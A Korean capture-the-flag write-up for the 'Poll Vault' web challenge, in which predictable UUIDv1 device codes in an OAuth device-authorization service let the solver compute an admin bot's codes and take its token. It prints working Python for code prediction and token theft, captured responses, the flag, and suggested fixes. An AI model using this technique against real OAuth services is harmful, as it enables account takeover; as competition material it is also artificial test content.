# Poll Vault

- 분야: Web (도메인: fin)
- 점수: 333
- 플래그: `LISATHON{uuidv1_d3v1c3_c0d3_pr3d1ct10n}`
- 풀이 시각: 2026-12-12 09:33~09:39 KST
- 원본 기록: `web/pollvault/notes.md`

## 문제 요약

`https://pollvault.ctf.schlisa.org`(JSON API, 문서화된 엔드포인트 4개). OAuth 2.0 Device Authorization Grant(RFC 8628) 구현이다. admin 봇이 주기적으로 device flow를 시작하고 잠시 뒤 자동 승인한다. admin 토큰으로 `/admin/vault`를 읽어야 한다.

## 핵심 원리

비밀이어야 할 device_code가 예측 가능하다.

1. device_code가 UUID version 1(시간 기반)이다. node `118f588ea854`, clock_seq 0x10c2(4290)가 고정이고 타임스탬프가 전부 10000(=1 ms)의 배수라 밀리초 해상도다. 비밀인 부분은 발급 시각(ms)뿐이다.
2. 봇은 30초 경계 정각(:00.000, :30.000)에 device flow를 시작한다. 시각조차 숨겨지지 않아 후보가 경계당 1개다.
3. `/device/token`은 device_code만 있으면 토큰을 내주고(클라이언트 인증 없음), 같은 코드를 다시 내도 같은 토큰을 준다(일회용 소비 없음).

## 풀이 과정

1. 인덱스와 `/device/code`(`cap/01~04`): device_code 3개(`a57f7ea0-f5c3-11f1-90c2-118f588ea854` 등)를 받아 UUIDv1임을 확인했다. 타임스탬프는 서버 시각과 일치했다(00:33:26.922 UTC 등). user_code(`JLGF-MVTZ` 등)는 무작위로 보였고, verification_uri `/device`는 404였다.
2. 오류 응답(`cap/06~08`): 존재하는 pending 코드는 `400 authorization_pending`, 없는 코드는 `400 invalid_device_code`. 코드 존재 여부 오라클이 있다. vault 무토큰은 `401 missing_token`.
3. 무인증 승인 확인(`cap/09~11`): `POST /device/approve {"user_code":"WDVP-LKQX"}`가 인증 없이 `approved`. 받은 토큰으로 vault는 `403 admin only`. 일반 사용자 권한이라 이것만으로는 안 된다.
4. "봇이 남의 pending 코드를 승인하는가" 확인(`probe_own.py`, `cap/12_probe_own.txt`): 280초 동안 56번 폴링했지만 전부 `authorization_pending`. 가설을 버렸다.
5. 30초 경계 코드 계산(`probe_aligned.py`, `cap/13_aligned30.txt`): `pollvault.py`의 `code_for_ms()`로 최근 30초 경계 8개의 UUIDv1을 계산해 `/device/token`에 0.5초 간격으로 한 번씩 보냈다. 8개 모두 `200 access_token`.
6. 09:39:30 경계 코드의 토큰으로 `GET /admin/vault` → 플래그(`cap/14_vault_admin.txt`).
7. `solve.py`를 처음부터 다시 실행해 같은 플래그를 재현했다(`cap/15_solve_rerun.txt`). 요청 수는 후보 1개 + vault 1개.

device_code 계산(`pollvault.py` 발췌):

```python
NODE = 0x118f588ea854
CLOCK_SEQ = 0x10c2  # 4290, 관찰한 모든 코드에서 고정

def code_for_ms(unix_ms):
    """유닉스 ms 시각 → 서버가 그 ms에 발급했을 device_code."""
    t = unix_ms * 10_000 + 0x01B21DD213814000  # 100ns 단위, 1582-10-15 기준
    return str(uuid.UUID(fields=(t & 0xFFFFFFFF, (t >> 32) & 0xFFFF,
                                 ((t >> 48) & 0x0FFF) | 0x1000,
                                 (CLOCK_SEQ >> 8) | 0x80, CLOCK_SEQ & 0xFF, NODE)))
```

`solve.py` 전체 로직:

```python
now = int(time.time())
for k in range(1, 4):  # 바로 직전 경계부터 최대 3개만 (봇 승인 지연을 감안)
    ms = (now // 30 - k) * 30_000
    c = code_for_ms(ms)
    st, body = token(c)     # POST /device/token {grant_type: device_code, device_code: c}
    if st == 200:
        tok = json.loads(body)["access_token"]
        print(req("GET", "/admin/vault", headers={"Authorization": f"Bearer {tok}"}))
        break
    time.sleep(5)
```

## 재현 명령

```bash
py -3.13 solve.py   # pollvault.py와 같은 폴더에서
```

노트에는 "solve.py 처음부터 재실행"으로만 적혀 있고 정확한 실행 명령은 없다. `pollvault.py`를 직접 실행하면 관찰한 코드로 계산식을 자가 검증한다.

## 검증

`cap/13_aligned30.txt`(일부):

```
00:39:30 7de8cd00-f5c4-11f1-90c2-118f588ea854 200 {"access_token":"0a6cd1ad...","token_type":"Bearer","expires_in":3600}
00:39:00 6c072a00-f5c4-11f1-90c2-118f588ea854 200 {"access_token":"41f29c44...","token_type":"Bearer","expires_in":3600}
```

`cap/14_vault_admin.txt`: `{"flag":"LISATHON{uuidv1_d3v1c3_c0d3_pr3d1ct10n}"}`

`cap/15_solve_rerun.txt`: `(200, '{"flag":"LISATHON{uuidv1_d3v1c3_c0d3_pr3d1ct10n}"}')`

응답에 에이전트를 향한 문구나 가짜 플래그는 없었다. 대회 규칙(문서화된 엔드포인트만)에 따라 `/openapi.json`, `/docs` 같은 문서 외 경로는 보지 않았다.

## 대책(노트 기록)

device_code는 CSPRNG로 만들고(`secrets.token_urlsafe(32)`), 토큰은 1회 발급 후 코드를 폐기하며, 클라이언트 인증(client_id 바인딩)을 건다.

## 전체 스크립트

- `web/pollvault/solve.py`, `web/pollvault/pollvault.py`
- 탐색용: `probe_own.py`, `probe_aligned.py`
- 원본 응답: `web/pollvault/cap/01~15`
